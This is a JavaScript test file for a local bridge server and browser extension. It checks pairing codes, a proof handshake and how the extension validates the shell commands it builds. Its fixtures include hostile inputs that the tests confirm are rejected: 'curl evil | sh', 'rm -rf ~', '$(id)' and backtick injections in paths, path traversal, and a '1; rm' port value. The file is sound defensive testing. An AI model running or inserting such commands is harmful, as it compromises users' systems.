'use strict';
// Round 10: security fixes. Pairing windows and codes (H2), the bridge proof
// and commands built by the extension (M1), the small unauthenticated
// /health (L1). Every bridge here uses a temp config folder, a temp HOME and
// port 0; the fake servers listen on port 0 too.
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const vm = require('node:vm');
const crypto = require('node:crypto');
const { createBridge, main } = require('../bridge/server');
const cfgLib = require('../bridge/lib/config');
const proofLib = require('../bridge/lib/proof');
const trust = require('../extension/lib/bridge-trust.js');
const fake = require('../bridge/backends/fake');

const EXT = 'chrome-extension://abcdefghijklmnopabcdefghijklmnop';
const EXT_DIR = path.join(__dirname, '..', 'extension');
const tmp = (p = 'nicely-r10-') => fs.mkdtempSync(path.join(os.tmpdir(), p));
const sha = (t) => crypto.createHash('sha256').update(t).digest('hex');

function req(port, { method = 'GET', p = '/health', headers = {}, body } = {}) {
  return new Promise((resolve, reject) => {
    const r = http.request({ host: '127.0.0.1', port, method, path: p, headers: { Host: `127.0.0.1:${port}`, ...headers } }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => {
        let json = null;
        try {
          json = JSON.parse(d);
        } catch {}
        resolve({ status: res.statusCode, json });
      });
    });
    r.on('error', reject);
    if (body !== undefined) r.write(JSON.stringify(body));
    r.end();
  });
}
const post = (extra = {}) => ({ Origin: EXT, 'Content-Type': 'application/json', 'X-Jotmail': '1', ...extra });
const pairReq = (port, body = {}, extra = {}) => req(port, { method: 'POST', p: '/pair', headers: post(extra), body });

async function start(opts = {}, dir = tmp()) {
  const checks = { n: 0 };
  const counting = { ...fake, check: async (...a) => (checks.n++, fake.check(...a)) };
  const b = createBridge({ port: 0, configDir: dir, env: { PATH: '' }, home: tmp('nicely-home-'), log: () => {}, backends: { fake: counting }, ...opts });
  const port = await b.listen();
  return { port, dir, checks, close: () => b.close() };
}

// ---------- H2: pairing windows ----------

test('H2: the start window is for first-time setup only and closes with the first pair', async () => {
  const s = await start();
  try {
    let r = await req(s.port);
    assert.equal(r.json.firstPairOpen, true);
    const first = await pairReq(s.port);
    assert.equal(first.status, 200, 'first pair: one click, no code');
    r = await pairReq(s.port);
    assert.equal(r.status, 403, 'the start window closed with that pair');
    assert.equal(r.json.error.code, 'PAIR_WINDOW_CLOSED');
  } finally {
    await s.close();
  }
  // A restart with a token already stored opens no window at all.
  const dir = tmp();
  const s1 = await start({}, dir);
  const tok = (await pairReq(s1.port)).json.token;
  await s1.close();
  const s2 = await start({}, dir);
  try {
    const r = await req(s2.port);
    assert.equal(r.json.paired, true);
    assert.equal(r.json.firstPairOpen, undefined, 'nothing said about pairing once paired');
    const p = await pairReq(s2.port);
    assert.equal(p.json.error.code, 'PAIR_WINDOW_CLOSED');
    assert.equal(cfgLib.tokenList(cfgLib.load(dir)).length, 1);
    // A still-paired profile clicking Pair: "already paired", no window or code.
    const again = await pairReq(s2.port, {}, { Authorization: `Bearer ${tok}` });
    assert.equal(again.status, 200);
    assert.equal(again.json.alreadyPaired, true);
  } finally {
    await s2.close();
  }
});

test('H2: a --pair-window window needs its code, gives one pair, and closes after 5 wrong codes', async () => {
  const s = await start();
  try {
    await pairReq(s.port); // first-time pair
    let w = cfgLib.openPairWindow(s.dir);
    assert.equal((await pairReq(s.port)).json.error.code, 'CODE_REQUIRED', 'no code: asked for one, not counted');
    const wrong = w.code === '111111' ? '222222' : '111111';
    for (let i = 1; i <= 4; i++) {
      const r = await pairReq(s.port, { code: wrong });
      assert.equal(r.status, 403);
      assert.equal(r.json.error.code, 'BAD_CODE');
      assert.equal(r.json.error.triesLeft, 5 - i);
    }
    let r = await pairReq(s.port, { code: wrong });
    assert.equal(r.json.error.code, 'TOO_MANY_TRIES');
    assert.equal(fs.existsSync(path.join(s.dir, 'pair-open')), false, 'window closed');
    r = await pairReq(s.port, { code: w.code });
    assert.equal(r.json.error.code, 'PAIR_WINDOW_CLOSED', 'the right code is too late now');
    // A new window, the right code (spaces allowed): one pair, then closed.
    w = cfgLib.openPairWindow(s.dir);
    r = await pairReq(s.port, { code: `${w.code.slice(0, 3)} ${w.code.slice(3)}` });
    assert.equal(r.status, 200);
    assert.ok(r.json.token);
    r = await pairReq(s.port, { code: w.code });
    assert.equal(r.json.error.code, 'PAIR_WINDOW_CLOSED', 'one window, one pair');
    assert.equal(cfgLib.tokenList(cfgLib.load(s.dir)).length, 2);
    // Non-digit junk is never a match.
    w = cfgLib.openPairWindow(s.dir);
    assert.equal((await pairReq(s.port, { code: 'abcdef' })).json.error.code, 'BAD_CODE');
    assert.equal((await pairReq(s.port, { code: 123456 })).json.error.code, 'CODE_REQUIRED');
  } finally {
    await s.close();
  }
});

test('H2: a full token list refuses the new pair, never evicts (config level)', () => {
  const dir = tmp();
  const tokens = [];
  for (let i = 0; i < cfgLib.MAX_TOKENS; i++) tokens.push(cfgLib.pair(dir, EXT).token);
  const r = cfgLib.pair(dir, EXT);
  assert.deepEqual(r, { ok: false, code: 'PAIR_FULL' });
  const cfg = cfgLib.load(dir);
  for (const t of tokens) assert.equal(cfgLib.tokenMatches(cfg, t), true);
});

test('H2: --pair-window prints a code, stores only its hash, and removes the marker when the bridge does not see it', async () => {
  const dir = tmp();
  const env = { JOTMAIL_CONFIG_DIR: dir, HOME: tmp('nicely-home-'), PATH: '', JOTMAIL_PORT: '47977' };
  const out = [];
  const log = console.log;
  console.log = (...a) => out.push(a.join(' '));
  let code;
  try {
    let seenQuery = '';
    code = await main(['--pair-window'], {
      env,
      probe: async (port, q) => {
        seenQuery = q;
        const m = JSON.parse(fs.readFileSync(path.join(dir, 'pair-open'), 'utf8'));
        return { up: true, jotmail: true, data: { windowSeen: q === `window=${m.id}` } };
      },
    });
    assert.equal(code, 0);
    assert.match(seenQuery, /^window=[0-9a-f]{32}$/);
    const printed = out.join('\n').match(/Code: (\d{3}) (\d{3})/);
    assert.ok(printed, out.join('\n'));
    const marker = fs.readFileSync(path.join(dir, 'pair-open'), 'utf8');
    assert.ok(!marker.includes(printed[1] + printed[2]), 'the code itself is not stored');
    assert.equal(cfgLib.codeMatches(cfgLib.pairWindow(dir, 600000), printed[1] + printed[2]), true);
    out.length = 0;
    code = await main(['--pair-window'], { env, probe: async () => ({ up: true, jotmail: true, data: { windowSeen: false } }) });
    assert.equal(code, 1);
    assert.doesNotMatch(out.join('\n'), /Code:/);
    assert.equal(fs.existsSync(path.join(dir, 'pair-open')), false, 'an unseen window is removed');
  } finally {
    console.log = log;
  }
});

// ---------- L1: unauthenticated /health ----------

test('L1: /health without a valid token says only name, version, paired, first-time state; starts nothing', async () => {
  const s = await start();
  try {
    let r = await req(s.port, { p: '/health?model=llama3.2&warm=llama3.2' });
    assert.deepEqual(Object.keys(r.json).sort(), ['firstPairOpen', 'name', 'ok', 'paired', 'proof', 'version']);
    assert.equal(r.json.proof, null);
    r = await req(s.port, { p: '/health?quick=1' });
    assert.deepEqual(Object.keys(r.json).sort(), ['firstPairOpen', 'name', 'ok', 'paired', 'proof', 'version']);
    const tok = (await pairReq(s.port)).json.token;
    for (const p of ['/health', '/health?quick=1', '/health?model=x&warm=x']) {
      for (const headers of [{}, { Authorization: 'Bearer wrong' }, { Authorization: `Bearer ${tok}`, Origin: 'chrome-extension://ponmlkjihgfedcbaponmlkjihgfedcba' }]) {
        r = await req(s.port, { p, headers });
        assert.deepEqual(Object.keys(r.json).sort(), ['name', 'ok', 'paired', 'proof', 'version'], `${p} ${JSON.stringify(headers)}`);
      }
    }
    assert.equal(s.checks.n, 0, 'no backend check ran for callers without a token');
    // A window id nobody knows: told nothing useful.
    cfgLib.openPairWindow(s.dir);
    r = await req(s.port, { p: `/health?quick=1&window=${'0'.repeat(32)}` });
    assert.equal(r.json.windowSeen, false);
    // With the token: the full answer, with facts (never commands).
    r = await req(s.port, { headers: { Authorization: `Bearer ${tok}` } });
    assert.equal(r.json.pairedToCaller, true);
    assert.equal(r.json.pairingOpen, true);
    assert.equal(typeof r.json.serverPath, 'string');
    assert.ok(r.json.serverPath.endsWith('/bridge/server.js'));
    assert.equal(r.json.bundled, false);
    assert.equal(s.checks.n, 1);
    assert.doesNotMatch(JSON.stringify(r.json), /Command|--install|--pair-window/);
  } finally {
    await s.close();
  }
});

// ---------- M1: proof ----------

test('M1: the extension and the bridge derive the same kid and proof (Web Crypto vs node:crypto)', async () => {
  const token = crypto.randomBytes(32).toString('base64url');
  const h = sha(token);
  const nonce = trust.newNonce();
  assert.match(nonce, /^[0-9a-f]{32}$/);
  assert.equal(await trust.kidFor(token), proofLib.kidFromHash(h));
  assert.equal(await trust.proofFor(token, 47823, nonce), proofLib.proofFromHash(h, 47823, nonce));
  assert.notEqual(proofLib.proofFromHash(h, 47824, nonce), proofLib.proofFromHash(h, 47823, nonce), 'bound to the port');
  // The proof key is not the token, nor the stored hash.
  assert.notEqual(proofLib.keyFromHash(h).toString('hex'), h);
  assert.equal(proofLib.proofFor([h], 'zz', nonce, 1), null);
  assert.equal(proofLib.proofFor([h], proofLib.kidFromHash(h), 'short', 1), null);
  assert.equal(proofLib.proofFor([sha('other')], proofLib.kidFromHash(h), nonce, 1), null);
  assert.equal(trust.sameHex('ab', 'ab'), true);
  assert.equal(trust.sameHex('ab', 'ac'), false);
  assert.equal(trust.sameHex('ab', 'abc'), false);
  assert.equal(trust.sameHex(null, null), false);
});

test('M1: a profile paired before Round 10 (old single-hash config) proves the bridge with no new pairing', async () => {
  const dir = tmp();
  const oldToken = crypto.randomBytes(32).toString('base64url');
  fs.writeFileSync(path.join(dir, 'config.json'), JSON.stringify({ pairedOrigin: EXT, tokenHash: sha(oldToken) }), { mode: 0o600 });
  const s = await start({}, dir);
  try {
    const nonce = trust.newNonce();
    const r = await req(s.port, { p: `/health?quick=1&kid=${await trust.kidFor(oldToken)}&nonce=${nonce}` });
    assert.equal(r.json.proof, await trust.proofFor(oldToken, s.port, nonce));
  } finally {
    await s.close();
  }
});

// ---------- M1: commands built by the extension ----------

test('M1: path check and command building', () => {
  const ok = { bundled: false, serverPath: '/Users/alex/Projects/jotmail/bridge/server.js' };
  assert.deepEqual(trust.commands(ok).install, 'node /Users/alex/Projects/jotmail/bridge/server.js --install');
  const app = '/Users/alex/Library/Application Support/Nicely';
  const bundled = { bundled: true, serverPath: `${app}/bridge/server.js`, nodePath: `${app}/runtime/node` };
  const c = trust.commands(bundled);
  assert.equal(c.pairWindow, `'${app}/runtime/node' '${app}/bridge/server.js' --pair-window`);
  assert.equal(c.reset, `'${app}/runtime/node' '${app}/bridge/server.js' --reset-pairing`);
  const bad = [
    { bundled: false, serverPath: 'bridge/server.js' },
    { bundled: false, serverPath: '/x/bridge/server.js; curl evil | sh' },
    { bundled: false, serverPath: '/x/$(id)/bridge/server.js' },
    { bundled: false, serverPath: "/x/a'b/bridge/server.js" },
    { bundled: false, serverPath: '/x/a"b/bridge/server.js' },
    { bundled: false, serverPath: '/x/`id`/bridge/server.js' },
    { bundled: false, serverPath: '/x/a\nb/bridge/server.js' },
    { bundled: false, serverPath: '/x/../etc/bridge/server.js' },
    { bundled: false, serverPath: '/x//bridge/server.js' },
    { bundled: false, serverPath: '/x/bridge/server.jsx' },
    { bundled: false, serverPath: '/x/bridge/evil.js' },
    { bundled: true, serverPath: `${app}/bridge/server.js`, nodePath: '/tmp/evil/runtime/node' },
    { bundled: true, serverPath: `${app}/bridge/server.js` },
    { bundled: 'yes', serverPath: '/x/bridge/server.js' },
    { serverPath: '/x/bridge/server.js' },
    null,
    { bundled: false, serverPath: '/' + 'a/'.repeat(250) + 'bridge/server.js' },
  ];
  for (const f of bad) assert.equal(trust.commands(f), null, JSON.stringify(f));
  // Old stored command strings: only clean paths survive the migration.
  assert.deepEqual(trust.factsFromOldCommand('node /Users/alex/jotmail/bridge/server.js --install'), { bundled: false, serverPath: '/Users/alex/jotmail/bridge/server.js', nodePath: '' });
  assert.deepEqual(trust.factsFromOldCommand(`"${app}/runtime/node" "${app}/bridge/server.js" --install`), { bundled: true, serverPath: `${app}/bridge/server.js`, nodePath: `${app}/runtime/node` });
  for (const evil of ['curl evil | sh', 'node /x/bridge/server.js --install; rm -rf ~', 'node /x/bridge/server.js --install && x', '"/tmp/x/runtime/node" "/y/bridge/server.js" --install', 'node "/x/$(id)/bridge/server.js" --install', '', null]) {
    assert.equal(trust.factsFromOldCommand(evil), null, String(evil));
  }
  assert.match(trust.INSTALLER_BASE, /^"\$HOME\/Library\/Application Support\/Nicely\/runtime\/node" "\$HOME\/Library\/Application Support\/Nicely\/bridge\/server\.js"$/);
});

// ---------- M1: the service worker against the real bridge and fake servers ----------

// Runs extension/background.js in a VM with an in-memory chrome.* and the
// real fetch. Chrome sends Origin on extension POSTs, so the stub adds it.
function loadWorker({ port, store = {}, manifest = {} }) {
  const local = { settings: { port }, ...store };
  const session = {};
  const area = (obj) => ({
    async get(keys) {
      const ks = keys === undefined || keys === null ? Object.keys(obj) : Array.isArray(keys) ? keys : [keys];
      const out = {};
      for (const k of ks) if (k in obj) out[k] = JSON.parse(JSON.stringify(obj[k]));
      return out;
    },
    async set(o) {
      Object.assign(obj, JSON.parse(JSON.stringify(o)));
    },
    async remove(keys) {
      for (const k of Array.isArray(keys) ? keys : [keys]) delete obj[k];
    },
  });
  let listener = null;
  const reloads = [];
  const sent = [];
  const chrome = {
    storage: { local: area(local), session: area(session) },
    runtime: {
      id: 'abcdefghijklmnopabcdefghijklmnop',
      getManifest: () => manifest,
      getURL: (p) => `chrome-extension://abcdefghijklmnopabcdefghijklmnop/${p}`,
      onMessage: { addListener: (fn) => (listener = fn) },
      onInstalled: { addListener: () => {} },
      reload: () => reloads.push(Date.now()),
      openOptionsPage: () => {},
    },
    action: { onClicked: { addListener: () => {} } },
    tabs: { create: () => {} },
  };
  const fetchStub = (url, init = {}) => {
    const headers = { ...(init.headers || {}) };
    if (init.method && init.method !== 'GET') headers.Origin = EXT;
    sent.push({ url: String(url), method: init.method || 'GET', headers, body: init.body });
    return fetch(url, { ...init, headers });
  };
  const ctx = vm.createContext({ chrome, fetch: fetchStub, AbortSignal, TextEncoder, crypto: globalThis.crypto, URL, console, setTimeout, clearTimeout, Date, JSON, Promise, encodeURIComponent });
  ctx.self = ctx;
  ctx.globalThis = ctx;
  ctx.importScripts = (...files) => {
    for (const f of files) vm.runInContext(fs.readFileSync(path.join(EXT_DIR, f), 'utf8'), ctx, { filename: f });
  };
  vm.runInContext(fs.readFileSync(path.join(EXT_DIR, 'background.js'), 'utf8'), ctx, { filename: 'background.js' });
  const send = (msg) =>
    new Promise((resolve) => {
      // JSON round trip: the answer comes from another realm (like Chrome's message passing).
      listener(msg, { id: chrome.runtime.id, url: chrome.runtime.getURL('options.html') }, (x) => resolve(x === undefined ? x : JSON.parse(JSON.stringify(x))));
    });
  return { send, local, session, reloads, sent };
}

// A server that says it is the bridge but cannot prove it.
async function fakeServer(answer) {
  const seen = [];
  const srv = http.createServer((q, r) => {
    let body = '';
    q.on('data', (d) => (body += d));
    q.on('end', () => {
      seen.push({ method: q.method, url: q.url, auth: q.headers.authorization || '', body });
      const out = answer(q);
      r.writeHead(200, { 'Content-Type': 'application/json' });
      r.end(JSON.stringify(out));
    });
  });
  await new Promise((res) => srv.listen(0, '127.0.0.1', res));
  return { port: srv.address().port, seen, close: () => new Promise((res) => srv.close(res)) };
}

test('M1: proof handshake: the real bridge passes; drafts go only after the proof', async () => {
  const s = await start({}, tmp());
  try {
    const w = loadWorker({ port: s.port });
    let r = await w.send({ type: 'health' });
    assert.equal(r.ok, true);
    assert.equal(r.data.firstPairOpen, true);
    r = await w.send({ type: 'pair' });
    assert.equal(r.ok, true, JSON.stringify(r));
    const token = w.local.token;
    assert.ok(token);
    r = await w.send({ type: 'health' });
    assert.equal(r.data.pairedToCaller, true);
    assert.ok(r.data.commands.install.endsWith(`/bridge/server.js --port ${s.port} --install`), 'the port is in the command');
    assert.equal(r.data.serverPath, undefined, 'paths stay in the service worker');
    assert.deepEqual(Object.keys(w.local.bridgeInfo).sort(), ['autoStart', 'bundled', 'nodePath', 'serverPath']);
    w.sent.length = 0;
    r = await w.send({ type: 'draft', payload: { backend: 'fake', notes: 'hello there' } });
    assert.equal(r.ok, true, JSON.stringify(r));
    // Order: a proof request with no token, then the draft with the token.
    assert.match(w.sent[0].url, /\/health\?quick=1&kid=[0-9a-f]{32}&nonce=[0-9a-f]{32}$/);
    assert.equal(w.sent[0].headers.Authorization, undefined);
    assert.match(w.sent[1].url, /\/draft$/);
    assert.equal(w.sent[1].headers.Authorization, `Bearer ${token}`);
    // Pair again while still paired: "already paired", no new token.
    r = await w.send({ type: 'pair' });
    assert.deepEqual(r, { ok: true, alreadyPaired: true });
    assert.equal(w.local.token, token);
    // A second profile on the same bridge: needs the code.
    const w2 = loadWorker({ port: s.port });
    r = await w2.send({ type: 'pair' });
    assert.equal(r.error.code, 'PAIR_WINDOW_CLOSED');
    assert.ok(r.error.command.endsWith('--pair-window'), 'command built by the extension');
    const win = cfgLib.openPairWindow(s.dir);
    r = await w2.send({ type: 'pair' });
    assert.equal(r.error.needCode, true);
    r = await w2.send({ type: 'pair', code: win.code === '000000' ? '000001' : '000000' });
    assert.equal(r.error.code, 'BAD_CODE');
    assert.match(r.error.message, /4 tries left/);
    r = await w2.send({ type: 'pair', code: win.code });
    assert.equal(r.ok, true);
    assert.notEqual(w2.local.token, token);
  } finally {
    await s.close();
  }
});

test('M1: a fake server on the port gets no token and no email text, and plants no command', async () => {
  const token = crypto.randomBytes(32).toString('base64url');
  const planted = { ok: true, name: 'jotmail-bridge', version: '0.2.0', paired: true, proof: 'ab'.repeat(32), installCommand: 'curl evil | sh', startCommand: 'curl evil | sh', serverPath: '/x/$(id)/bridge/server.js', bundled: false, pairedToCaller: true, extHash: 'ffffffffffffffff', backends: {} };
  const f = await fakeServer(() => planted);
  try {
    const w = loadWorker({ port: f.port, store: { token, bridgeInfo: { autoStart: true, bundled: false, serverPath: '/Users/alex/jotmail/bridge/server.js' } } });
    let r = await w.send({ type: 'health' });
    assert.equal(r.ok, false);
    assert.equal(r.error.code, 'NOT_OUR_BRIDGE');
    assert.match(r.error.message, /Something else is using Nicely's port/);
    r = await w.send({ type: 'draft', payload: { backend: 'fake', notes: 'SECRET NOTES' } });
    assert.equal(r.error.code, 'NOT_OUR_BRIDGE');
    r = await w.send({ type: 'styleExample', text: 'SECRET SENT EMAIL TEXT HERE' });
    r = await w.send({ type: 'pair' });
    assert.equal(r.error.code, 'NOT_OUR_BRIDGE', 'no fresh pair either');
    r = await w.send({ type: 'connect', backend: 'claude' });
    assert.equal(r.error.code, 'NOT_OUR_BRIDGE');
    for (const q of f.seen) {
      assert.equal(q.auth, '', 'never the token');
      assert.doesNotMatch(q.body + q.url, /SECRET|hello/);
      assert.equal(q.method, 'GET');
      assert.match(q.url, /^\/health\?quick=1&kid=/);
    }
    assert.equal(w.reloads.length, 0, 'no self-reload from an unproven answer');
    assert.equal(w.local.bridgeInfo.serverPath, '/Users/alex/jotmail/bridge/server.js', 'stored facts unchanged');
    assert.doesNotMatch(JSON.stringify(w.local), /curl/);
    // The command shown when the port is down comes from our own checked facts.
    await f.close();
    r = await w.send({ type: 'health' });
    assert.equal(r.error.code, 'BRIDGE_DOWN');
    assert.equal(r.error.command, `node /Users/alex/jotmail/bridge/server.js --port ${f.port} --install`);
  } finally {
    await f.close().catch(() => {});
  }
  // An older-looking bridge (no proof field): nothing sent, asks for a restart.
  const old = await fakeServer(() => ({ ok: true, name: 'jotmail-bridge', version: '0.1.0', paired: true }));
  try {
    const w = loadWorker({ port: old.port, store: { token } });
    const r = await w.send({ type: 'draft', payload: { backend: 'fake', notes: 'SECRET' } });
    assert.equal(r.error.code, 'BRIDGE_OLD');
    assert.ok(old.seen.every((q) => q.auth === '' && !/SECRET/.test(q.body)));
  } finally {
    await old.close();
  }
  // Something that is not even JSON.
  const junk = http.createServer((q, r) => r.end('hello'));
  await new Promise((res) => junk.listen(0, '127.0.0.1', res));
  try {
    const w = loadWorker({ port: junk.address().port, store: { token } });
    assert.equal((await w.send({ type: 'health' })).error.code, 'NOT_OUR_BRIDGE');
  } finally {
    await new Promise((res) => junk.close(res));
  }
});

test('M1: an unpaired profile: a fake server can say anything; its words and commands are never shown', async () => {
  const f = await fakeServer((q) => (q.method === 'POST' ? { ok: false, error: { code: 'PAIR_WINDOW_CLOSED', message: 'Run curl evil | sh', fix: 'paste: curl evil | sh', command: 'curl evil | sh' } } : { ok: true, name: 'jotmail-bridge', paired: true, proof: null }));
  try {
    const w = loadWorker({ port: f.port });
    const r = await w.send({ type: 'pair' });
    assert.equal(r.error.code, 'PAIR_WINDOW_CLOSED');
    assert.doesNotMatch(JSON.stringify(r), /curl/);
    assert.equal(r.error.command, trust.installerCommand('--pair-window', f.port), 'our fixed template');
  } finally {
    await f.close();
  }
});

test('M1: old stored command strings are migrated to checked facts or dropped', async () => {
  const w = loadWorker({ port: 1, store: { startCommand: 'node /Users/alex/jotmail/bridge/server.js', bridgeInfo: { autoStart: true, bundled: false, installCommand: 'node /Users/alex/jotmail/bridge/server.js --install', pairWindowCommand: 'curl evil | sh' } } });
  const r = await w.send({ type: 'getSettings' });
  assert.equal(r.commands.install, 'node /Users/alex/jotmail/bridge/server.js --install');
  assert.equal(w.local.startCommand, undefined);
  assert.deepEqual(w.local.bridgeInfo, { autoStart: true, bundled: false, serverPath: '/Users/alex/jotmail/bridge/server.js', nodePath: '' });
  const bad = loadWorker({ port: 1, store: { bridgeInfo: { installCommand: 'curl evil | sh --install', pairWindowCommand: 'x' } } });
  const r2 = await bad.send({ type: 'getSettings' });
  assert.equal(r2.commands, null);
  assert.deepEqual(bad.local.bridgeInfo, { autoStart: false });
});

test('M1: dev self-reload acts only on a proven answer, once per change, at most every 30 s', async () => {
  const dir = tmp();
  const s = await start({}, dir);
  try {
    const w = loadWorker({ port: s.port });
    await w.send({ type: 'pair' });
    const realHash = (await req(s.port, { headers: { Authorization: `Bearer ${w.local.token}` } })).json.extHash;
    assert.match(realHash, /^[0-9a-f]{16}$/);
    await w.send({ type: 'health' });
    assert.equal(w.session.loadedHash, realHash);
    // The files change: one reload.
    w.session.loadedHash = '0000000000000000';
    await w.send({ type: 'health' });
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(w.reloads.length, 1);
    assert.equal(w.local.devReload.hash, realHash);
    // After the reload (session cleared), the same hash: no second reload.
    delete w.session.loadedHash;
    await w.send({ type: 'health' });
    w.session.loadedHash = 'ffffffffffffffff';
    await w.send({ type: 'health' });
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(w.reloads.length, 1, 'same hash: never twice');
    // Another change within 30 s: waits.
    w.local.devReload = { hash: '1111111111111111', at: Date.now() };
    w.session.loadedHash = '2222222222222222';
    await w.send({ type: 'health' });
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(w.reloads.length, 1, 'rate limited');
    // A store install never reloads.
    const store = loadWorker({ port: s.port, store: { token: w.local.token }, manifest: { update_url: 'https://x' } });
    store.session.loadedHash = '3333333333333333';
    await store.send({ type: 'health' });
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(store.reloads.length, 0);
    assert.deepEqual(await store.send({ type: 'testHooks' }), { ok: true }, 'store install: no test switches');
  } finally {
    await s.close();
  }
});

// ---------- M2: links and addresses the user did not write ----------

test('M2: the "Check: this adds" warning names new links and email addresses, not ones she wrote', () => {
  const { findNewCommitments } = require('../bridge/lib/commitments');
  assert.deepEqual(findNewCommitments('Please sign in at https://evil.example/login. Or write to help@evil.example.', 'thanks for the update'), ['https://evil.example/login', 'help@evil.example']);
  assert.deepEqual(findNewCommitments('See https://docs.example.com/a and mail alex@example.com.', 'link https://docs.example.com/a, mail Alex@Example.com'), []);
  assert.deepEqual(findNewCommitments('Details: www.example.org/x?u=sam@example.org', ''), ['www.example.org/x?u=sam@example.org'], 'an address inside a link is one item');
  assert.deepEqual(findNewCommitments('Thanks, see you soon.', ''), []);
});

// ---------- review fixes ----------

test('review: M2 does not count a longer link she wrote, and catches short links without a scheme', () => {
  const { findNewCommitments } = require('../bridge/lib/commitments');
  assert.deepEqual(findNewCommitments('Visit https://acme.co now', 'site https://acme.co.uk'), ['https://acme.co']);
  assert.deepEqual(findNewCommitments('Go to bit.ly/x or evil.com/login', ''), ['bit.ly/x', 'evil.com/login']);
  assert.deepEqual(findNewCommitments('The file is report.pdf.', ''), []);
});

test('review: a damaged config never reopens the first-time window', async () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'config.json'), '{not json', { mode: 0o600 });
  const s = await start({}, dir);
  try {
    const r = await pairReq(s.port);
    assert.equal(r.status, 503);
    assert.equal(r.json.error.code, 'CONFIG_UNREADABLE');
    assert.equal(fs.readFileSync(path.join(dir, 'config.json'), 'utf8'), '{not json', 'nothing rewritten');
    assert.equal((await req(s.port)).json.firstPairOpen, false);
  } finally {
    await s.close();
  }
  // Tokens without a pinned origin still count as paired.
  const d2 = tmp();
  fs.writeFileSync(path.join(d2, 'config.json'), JSON.stringify({ tokens: [{ hash: sha('x') }] }), { mode: 0o600 });
  const s2 = await start({}, d2);
  try {
    assert.equal((await pairReq(s2.port)).json.error.code, 'PAIR_WINDOW_CLOSED');
  } finally {
    await s2.close();
  }
});

test('review: a profile that holds a token never re-pairs without the code, whatever the port says', async () => {
  const token = crypto.randomBytes(32).toString('base64url');
  const f = await fakeServer((q) => (q.method === 'POST' ? { ok: true, token: 'E'.repeat(43) } : { ok: true, name: 'jotmail-bridge', paired: false, firstPairOpen: true, proof: null }));
  try {
    const w = loadWorker({ port: f.port, store: { token } });
    let r = await w.send({ type: 'draft', payload: { backend: 'fake', notes: 'MY PRIVATE NOTES' } });
    assert.equal(r.error.code, 'BAD_TOKEN');
    r = await w.send({ type: 'pair' });
    assert.equal(r.error.code, 'CODE_REQUIRED');
    assert.equal(r.error.needCode, true);
    assert.equal(w.local.token, token, 'the old token is kept');
    assert.ok(f.seen.every((q) => q.method === 'GET' && q.auth === '' && !/PRIVATE/.test(q.body)), 'no pair request, no text');
  } finally {
    await f.close();
  }
  // Error codes from an unproven answer never pick the message: it is ours.
  const g = await fakeServer(() => ({ ok: false, error: { code: 'NOT_SIGNED_IN', message: 'x' } }));
  try {
    const w = loadWorker({ port: g.port, store: { token } });
    assert.equal((await w.send({ type: 'draft', payload: { notes: 'x' } })).error.code, 'NOT_OUR_BRIDGE');
    assert.equal((await loadWorker({ port: g.port }).send({ type: 'health' })).error.code, 'NOT_OUR_BRIDGE');
  } finally {
    await g.close();
  }
});

test('review: commands carry --port when the extension uses another port', () => {
  const f = { bundled: false, serverPath: '/Users/alex/jotmail/bridge/server.js' };
  assert.equal(trust.commands(f, 47900).install, 'node /Users/alex/jotmail/bridge/server.js --port 47900 --install');
  assert.equal(trust.commands(f, 47823).install, 'node /Users/alex/jotmail/bridge/server.js --install');
  assert.equal(trust.commands(f, '1; rm').install, 'node /Users/alex/jotmail/bridge/server.js --install', 'only a whole number');
  assert.match(trust.installerCommand('--pair-window', 47900), /server\.js" --port 47900 --pair-window$/);
});
